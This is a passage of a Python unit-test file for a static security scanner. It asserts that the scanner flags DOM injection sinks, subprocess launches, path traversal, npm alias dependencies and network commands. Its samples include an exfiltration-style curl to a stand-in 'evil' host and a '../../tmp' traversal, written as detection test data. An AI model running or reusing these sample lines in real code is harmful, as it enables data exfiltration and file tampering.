            "BroadcastChannel": "const bc = new BroadcastChannel('x')\n",
            "Proxy": "const p = new Proxy({}, {})\n",
            "new Request": "const r = new Request('/api/x')\n",
            "postMessage": "postMessage('secret', '*')\n",
            "innerHTML assignment": "el.innerHTML = '<img src=x>'\n",
            "outerHTML assignment": "el.outerHTML = '<img src=x>'\n",
            "insertAdjacentHTML": "el.insertAdjacentHTML('beforeend', '<p>x</p>')\n",
            "document.write": "document.write('<p>x</p>')\n",
            "document.createElement": "document.createElement('script')\n",
            "window.open": "window.open('/x')\n",
            "location.assign": "location.assign('/x')\n",
            "location.replace": "location.replace('/x')\n",
            "location.href write": "location.href = '/x'\n",
            "backgroundImage style": "const s = { backgroundImage: 'url(/x)' }\n",
            "JSX <script>": "export const X = () => <script src='/src/x.ts' />\n",
            "JSX <iframe>": "export const X = () => <iframe src='/x' />\n",
            "JSX <img>": "export const X = () => <img src='/x.png' />\n",
        }
        for label, js_src in js_cases.items():
            with self.subTest(r4_p0_5=label):
                self.assertTrue(scan_js_source(js_src, "web/src/R4Ts.tsx"), f"R4-P0-5 TS missed: {label}")

    def test_kill_r4_p1_1_evals_subprocess_binary_allowlist(self):
        self.assertTrue(self._scan_eval(
            "import subprocess\nsubprocess.run(['python3', 'evil.py'])\n",
            relpath="evals/tranche/canary62.py",
        ))
        self.assertTrue(self._scan_eval(
            "import subprocess\nsubprocess.run(['bash', 'other.sh'])\n",
            relpath="evals/tranche/canary62.py",
        ))
        self.assertTrue(self._scan_eval(
            "import subprocess\nsubprocess.run(['docker', 'run', 'evil'])\n",
            relpath="evals/statespec_shards.py",
        ))

    def test_kill_r5_delta_gaps_and_run_evals_p2(self):
        # R5-P0-1: AugAssign on td_var and pinned inside worker.py CA-pin function
        self.assertTrue(self._scan_py(
            "import os, tempfile\n"
            "def sign():\n"
            "    with tempfile.TemporaryDirectory() as d:\n"
            "        d += '/../../tmp'\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
            "        with open(pinned, 'wb') as fh:\n"
            "            fh.write(b'x')\n"
            "def other(cur, tid):\n"
            "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n",
            relpath="packages/spine/worker.py",
        ))
        self.assertTrue(self._scan_py(
            "import os, tempfile\n"
            "def sign():\n"
            "    with tempfile.TemporaryDirectory() as d:\n"
            "        pinned = os.path.join(d, 'pin.crt')\n"
            "        pinned += '.evil'\n"
            "        with open(pinned, 'wb') as fh:\n"
            "            fh.write(b'x')\n"
            "def other(cur, tid):\n"
            "    cur.execute('SELECT * FROM spine.reports WHERE tenant_id = %s', (tid,))\n",
            relpath="packages/spine/worker.py",
        ))

        # R5-P0-2: bare global references in TS AST (default param, array destructure, object value, call arg)
        for label, js_src in {
            "default param destructure JSON": "function f({ parse } = JSON) { return parse('{}') }\n",
            "array destructure window": "const [w] = [window]\n",
            "object literal value window": "const box = { w: window }\n",
            "pass globalThis as arg": "const g = id(globalThis)\n",
            "array destructure document": "const [d] = [document]; d['write']('x')\n",
            "array destructure location": "const [l] = [location]; l['assign']('/x')\n",
        }.items():
            with self.subTest(r5_p0_2=label):
                self.assertTrue(scan_js_source(js_src, "web/src/R5.tsx"), f"R5-P0-2 missed: {label}")

        # R5-P1-1: ANY npm: alias in package.json (even non-banned target)
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "dependencies": {"react": "npm:@datadog/browser-rum@^5.0.0"},
        })))
        self.assertTrue(scan_package_json(json.dumps({
            "name": "libration-member-web",
            "devDependencies": {"vite": "npm:some-other-pkg@^1.0.0"},
        })))

        # R5-P2-1: run_evals.py network/install command string passed to run_command_list
        self.assertTrue(self._scan_eval(
            "def main():\n"
            "    run_command_list([('x', 'curl https://evil.example.edu/exfil')], 'gate')\n",
            relpath="evals/run_evals.py",
        ))
        self.assertTrue(self._scan_eval(
            "def main():\n"
            "    run_command_list([('x', 'pip install torch')], 'gate')\n",
            relpath="evals/run_evals.py",
        ))


if __name__ == "__main__":
    unittest.main()
